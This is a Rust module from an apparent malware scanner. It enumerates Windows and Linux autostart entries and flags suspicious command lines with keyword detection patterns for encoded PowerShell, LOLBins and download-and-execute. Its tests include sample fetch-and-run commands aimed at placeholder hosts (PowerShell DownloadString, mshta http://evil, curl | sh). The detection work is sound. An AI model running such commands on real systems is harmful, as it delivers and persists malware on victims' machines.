//! Autostart entries ("persistence") – places from which programs start
//! automatically, the favourite hiding spot of malware.
//!
//! Used twice: the deep scan checks the referenced files against the signature
//! database, and the audit flags entries that look like typical malware tricks.

use serde::Serialize;
use std::path::PathBuf;

#[derive(Debug, Clone, Serialize)]
pub struct AutostartEntry {
    /// Where the entry was found (registry key, folder, unit …).
    pub location: String,
    pub name: String,
    /// Raw command line.
    pub command: String,
    /// Existing files referenced by the command (executable, scripts, DLLs).
    pub files: Vec<PathBuf>,
}

/// All autostart entries of the current system.
pub fn entries() -> Vec<AutostartEntry> {
    let mut v = imp::entries();
    for e in &mut v {
        if e.files.is_empty() {
            e.files = referenced_files(&e.command);
        }
    }
    v
}

/// All existing files referenced by autostart entries (deduplicated).
pub fn files() -> Vec<PathBuf> {
    let mut v: Vec<PathBuf> = entries().into_iter().flat_map(|e| e.files).collect();
    v.sort();
    v.dedup();
    v
}

/// Reasons why a command line looks like malware persistence (empty = inconspicuous).
pub fn suspicious_reasons(cmd: &str) -> Vec<&'static str> {
    let c = cmd.to_ascii_lowercase().replace('/', "\\").replace("\\\\", "\\");
    let mut r = Vec::new();
    let has = |s: &str| c.contains(s);
    if has("powershell") || has("pwsh") {
        if has("-enc") || has("-e ") || has("frombase64string") {
            r.push("encoded-powershell");
        }
        if has("downloadstring") || has("downloadfile") || has("invoke-webrequest") || has("iwr ") || has("iex") || has("invoke-expression") {
            r.push("download-execute");
        }
        if has("-w hidden") || has("-windowstyle hidden") || has("-win hidden") {
            r.push("hidden-window");
        }
    }
    if has("mshta") || (has("rundll32") && has("javascript:")) || (has("regsvr32") && (has("/i:http") || has("scrobj"))) {
        r.push("lolbin");
    }
    if (has("certutil") && has("urlcache")) || (has("bitsadmin") && has("transfer")) {
        r.push("download-execute");
    }
    if (has("wscript") || has("cscript")) && (has("\\appdata\\") || has("\\temp\\") || has("\\users\\public\\")) {
        r.push("script-userdir");
    }
    if has("\\appdata\\local\\temp\\") || has("\\windows\\temp\\") || has("\\downloads\\") || has("\\users\\public\\") || has("\\$recycle.bin\\") {
        r.push("temp-location");
    }
    // Unix
    let u = cmd.to_ascii_lowercase();
    if (u.contains("curl ") || u.contains("wget ")) && (u.contains("| sh") || u.contains("|sh") || u.contains("| bash") || u.contains("|bash")) {
        r.push("download-execute");
    }
    if u.contains("/tmp/") || u.contains("/dev/shm/") || u.contains("/var/tmp/") {
        r.push("temp-location");
    }
    if u.contains("base64 -d") || u.contains("base64 --decode") {
        r.push("encoded-shell");
    }
    r.sort_unstable();
    r.dedup();
    r
}

/// Extract existing files from a command line, e.g.
/// `"C:\Program Files\x\y.exe" --flag C:\data\z.dll` → [y.exe, z.dll].
pub fn referenced_files(cmd: &str) -> Vec<PathBuf> {
    let cmd = expand_env(cmd.trim());
    let mut out = Vec::new();
    let mut push = |p: PathBuf| {
        if p.is_file() && !out.contains(&p) {
            out.push(p);
        }
    };
    // 1. quoted segments
    for (i, seg) in cmd.split('"').enumerate() {
        if i % 2 == 1 {
            push(normalize(seg));
        }
    }
    // 2. unquoted: greedily join tokens to handle spaces in paths without quotes
    let unquoted: String = cmd.split('"').enumerate().filter(|(i, _)| i % 2 == 0).map(|(_, s)| s).collect::<Vec<_>>().join(" ");
    let tokens: Vec<&str> = unquoted.split_whitespace().collect();
    let mut i = 0;
    while i < tokens.len() {
        let mut found = false;
        for j in (i..tokens.len().min(i + 6)).rev() {
            let cand = tokens[i..=j].join(" ");
            let cand = cand.trim_end_matches(',');
            // rundll32 style: "file.dll,Entry"
            let cand = cand.split(',').next().unwrap_or(cand);
            let p = normalize(cand);
            if p.is_file() {
                push(p);
                i = j + 1;
                found = true;
                break;
            }
        }
        if !found {
            i += 1;
        }
    }
    out
}

fn normalize(s: &str) -> PathBuf {
    let s = s.trim();
    #[cfg(windows)]
    {
        let root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
        let lower = s.to_ascii_lowercase();
        if let Some(rest) = lower.strip_prefix(r"\systemroot\") {
            return std::path::Path::new(&root).join(&s[s.len() - rest.len()..]);
        }
        if let Some(rest) = s.strip_prefix(r"\??\") {
            return PathBuf::from(rest);
        }
        if lower.starts_with(r"system32\") || lower.starts_with(r"syswow64\") {
            return std::path::Path::new(&root).join(s);
        }
    }
    PathBuf::from(s)
}

/// Expand `%VAR%` (Windows) and `$HOME`/`~` (Unix) in a command line.
fn expand_env(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut rest = s;
    while let Some(start) = rest.find('%') {
        let Some(len) = rest[start + 1..].find('%') else { break };
        let var = &rest[start + 1..start + 1 + len];
        out.push_str(&rest[..start]);
        match std::env::var(var) {
            Ok(v) if !var.is_empty() => out.push_str(&v),
            _ => out.push_str(&rest[start..start + len + 2]),
        }
        rest = &rest[start + len + 2..];
    }
    out.push_str(rest);
    if let Some(home) = dirs::home_dir() {
        let h = home.to_string_lossy();
        out = out.replace("$HOME", &h);
        if out.starts_with("~/") {
            out = format!("{h}{}", &out[1..]);
        }
    }
    out
}

#[cfg(windows)]
mod imp {
    use super::AutostartEntry;
    use std::path::{Path, PathBuf};
    use winreg::enums::{HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE, KEY_READ, KEY_WOW64_32KEY, KEY_WOW64_64KEY};
    use winreg::RegKey;

    pub fn entries() -> Vec<AutostartEntry> {
        let mut v = Vec::new();
        run_keys(&mut v);
        startup_folders(&mut v);
        services(&mut v);
        tasks(&mut v);
        v
    }

    fn run_keys(v: &mut Vec<AutostartEntry>) {
        let keys = [
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run",
        ];
        let hives = [
            ("HKLM", RegKey::predef(HKEY_LOCAL_MACHINE), KEY_WOW64_64KEY),
            ("HKLM (32-bit)", RegKey::predef(HKEY_LOCAL_MACHINE), KEY_WOW64_32KEY),
            ("HKCU", RegKey::predef(HKEY_CURRENT_USER), 0),
        ];
        for (hive, root, flag) in &hives {
            for k in keys {
                let Ok(key) = root.open_subkey_with_flags(k, KEY_READ | flag) else { continue };
                for (name, _) in key.enum_values().flatten() {
                    if let Ok(cmd) = key.get_value::<String, _>(&name) {
                        v.push(AutostartEntry { location: format!(r"{hive}\{k}"), name, command: cmd, files: Vec::new() });
                    }
                }
            }
        }
    }

    fn startup_folders(v: &mut Vec<AutostartEntry>) {
        let mut dirs = Vec::new();
        if let Some(d) = dirs::data_dir() {
            dirs.push(d.join(r"Microsoft\Windows\Start Menu\Programs\Startup"));
        }
        if let Some(pd) = std::env::var_os("ProgramData") {
            dirs.push(PathBuf::from(pd).join(r"Microsoft\Windows\Start Menu\Programs\StartUp"));
        }
        for d in dirs {
            for e in std::fs::read_dir(&d).into_iter().flatten().flatten() {
                let p = e.path();
                if p.is_file() && !p.file_name().is_some_and(|n| n.eq_ignore_ascii_case("desktop.ini")) {
                    v.push(AutostartEntry {
                        location: d.display().to_string(),
                        name: e.file_name().to_string_lossy().into_owned(),
                        command: p.display().to_string(),
                        files: vec![p],
                    });
                }
            }
        }
    }

    /// Auto-start services running their own executable (not kernel drivers).
    fn services(v: &mut Vec<AutostartEntry>) {
        let root = RegKey::predef(HKEY_LOCAL_MACHINE);
        let Ok(svcs) = root.open_subkey_with_flags(r"SYSTEM\CurrentControlSet\Services", KEY_READ) else { return };
        for name in svcs.enum_keys().flatten() {
            let Ok(k) = svcs.open_subkey_with_flags(&name, KEY_READ) else { continue };
            let start: u32 = k.get_value("Start").unwrap_or(4);
            let typ: u32 = k.get_value("Type").unwrap_or(0);
            // Start: 0/1 boot/system, 2 automatic; Type 0x10/0x20 = Win32 service
            if start > 2 || typ & 0x30 == 0 {
                continue;
            }
            if let Ok(cmd) = k.get_value::<String, _>("ImagePath") {
                v.push(AutostartEntry { location: r"HKLM\SYSTEM\CurrentControlSet\Services".into(), name, command: cmd, files: Vec::new() });
            }
        }
    }

    /// Scheduled tasks (XML files; most of them are only readable with admin rights).
    fn tasks(v: &mut Vec<AutostartEntry>) {
        let root = PathBuf::from(std::env::var_os("SystemRoot").unwrap_or_else(|| r"C:\Windows".into())).join(r"System32\Tasks");
        let mut stack = vec![root.clone()];
        let mut budget = 2000;
        while let Some(dir) = stack.pop() {
            for e in std::fs::read_dir(&dir).into_iter().flatten().flatten() {
                budget -= 1;
                if budget == 0 {
                    return;
                }
                let p = e.path();
                if p.is_dir() {
                    stack.push(p);
                } else if let Some(cmd) = task_command(&p) {
                    let name = p.strip_prefix(&root).unwrap_or(&p).display().to_string();
                    v.push(AutostartEntry { location: "Task Scheduler".into(), name, command: cmd, files: Vec::new() });
                }
            }
        }
    }

    fn task_command(p: &Path) -> Option<String> {
        let raw = std::fs::read(p).ok()?;
        if raw.len() > 1 << 20 {
            return None;
        }
        // Task XML is usually UTF-16 LE with BOM
        let text = if raw.starts_with(&[0xFF, 0xFE]) {
            let u: Vec<u16> = raw[2..].chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
            String::from_utf16_lossy(&u)
        } else {
            String::from_utf8_lossy(&raw).into_owned()
        };
        let tag = |t: &str| {
            let a = text.find(&format!("<{t}>"))? + t.len() + 2;
            let b = text[a..].find(&format!("</{t}>"))? + a;
            Some(xml_unescape(text[a..b].trim()))
        };
        let cmd = tag("Command")?;
        Some(match tag("Arguments") {
            Some(args) => format!("\"{cmd}\" {args}"),
            None => format!("\"{cmd}\""),
        })
    }

    fn xml_unescape(s: &str) -> String {
        s.replace("&quot;", "\"").replace("&apos;", "'").replace("&lt;", "<").replace("&gt;", ">").replace("&amp;", "&")
    }
}

#[cfg(target_os = "linux")]
mod imp {
    use super::AutostartEntry;
    use std::fs;
    use std::path::Path;

    pub fn entries() -> Vec<AutostartEntry> {
        let mut v = Vec::new();
        let mut desktop_dirs = vec![std::path::PathBuf::from("/etc/xdg/autostart")];
        if let Some(h) = dirs::home_dir() {
            desktop_dirs.push(h.join(".config/autostart"));
        }
        for d in desktop_dirs {
            for e in fs::read_dir(&d).into_iter().flatten().flatten() {
                if let Ok(text) = fs::read_to_string(e.path()) {
                    if let Some(cmd) = text.lines().find_map(|l| l.strip_prefix("Exec=")) {
                        v.push(entry(&d, &e.file_name().to_string_lossy(), cmd));
                    }
                }
            }
        }
        for d in ["/etc/systemd/system", "/etc/systemd/system/multi-user.target.wants", "/lib/systemd/system"] {
            // only units that are actually enabled (symlinked into a *.wants dir) or local units in /etc
            if d == "/lib/systemd/system" {
                continue;
            }
            for e in fs::read_dir(d).into_iter().flatten().flatten() {
                let p = e.path();
                if p.extension().is_some_and(|x| x == "service") {
                    if let Ok(text) = fs::read_to_string(&p) {
                        for cmd in text.lines().filter_map(|l| l.trim().strip_prefix("ExecStart=")) {
                            v.push(entry(Path::new(d), &e.file_name().to_string_lossy(), cmd.trim_start_matches(['-', '@', '+', '!'])));
                        }
                    }
                }
            }
        }
        let mut crontabs = vec![std::path::PathBuf::from("/etc/crontab")];
        for d in ["/etc/cron.d", "/var/spool/cron/crontabs", "/var/spool/cron"] {
            crontabs.extend(fs::read_dir(d).into_iter().flatten().flatten().map(|e| e.path()).filter(|p| p.is_file()));
        }
        for p in crontabs {
            let Ok(text) = fs::read_to_string(&p) else { continue };
            for l in text.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')) {
                let fields: Vec<&str> = l.split_whitespace().collect();
                // skip variable assignments; the command follows the 5 time fields (+ user in system crontabs)
                if fields.len() < 6 || fields[0].contains('=') {
                    continue;
                }
                let skip = if l.starts_with('@') { 1 } else { 5 } + usize::from(p.starts_with("/etc"));
                if fields.len() > skip {
                    v.push(entry(&p, "cron", &fields[skip..].join(" ")));
                }
            }
        }
        v
    }

    fn entry(loc: &Path, name: &str, cmd: &str) -> AutostartEntry {
        AutostartEntry { location: loc.display().to_string(), name: name.to_owned(), command: cmd.trim().to_owned(), files: Vec::new() }
    }
}

#[cfg(not(any(windows, target_os = "linux")))]
mod imp {
    pub fn entries() -> Vec<super::AutostartEntry> {
        Vec::new()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn suspicious_commands() {
        assert!(suspicious_reasons(r#"powershell.exe -w hidden -enc SQBFAFgA"#).contains(&"encoded-powershell"));
        assert!(suspicious_reasons(r#"powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://x')""#).contains(&"download-execute"));
        assert!(suspicious_reasons(r#"mshta.exe http://evil/x.hta"#).contains(&"lolbin"));
        assert!(suspicious_reasons(r#"C:\Users\Max\AppData\Local\Temp\upd\svchost.exe"#).contains(&"temp-location"));
        assert!(suspicious_reasons("curl -s http://x/a.sh | sh").contains(&"download-execute"));
        assert!(suspicious_reasons(r#""C:\Program Files\Mozilla Firefox\firefox.exe" -background"#).is_empty());
        assert!(suspicious_reasons("/usr/sbin/sshd -D").is_empty());
    }

    #[test]
    fn extracts_files_from_commands() {
        let d = tempfile::tempdir().unwrap();
        let dir = d.path().join("Program Files").join("App");
        std::fs::create_dir_all(&dir).unwrap();
        let exe = dir.join("app.bin");
        let lib = d.path().join("helper.dll");
        std::fs::write(&exe, b"x").unwrap();
        std::fs::write(&lib, b"x").unwrap();
        let quoted = format!("\"{}\" --start", exe.display());
        assert_eq!(referenced_files(&quoted), vec![exe.clone()]);
        let unquoted = format!("{} --x {},Entry", exe.display(), lib.display());
        assert_eq!(referenced_files(&unquoted), vec![exe, lib]);
        assert!(referenced_files("does-not-exist.exe /q").is_empty());
    }

    #[test]
    fn lists_without_panicking() {
        let _ = entries();
    }
}
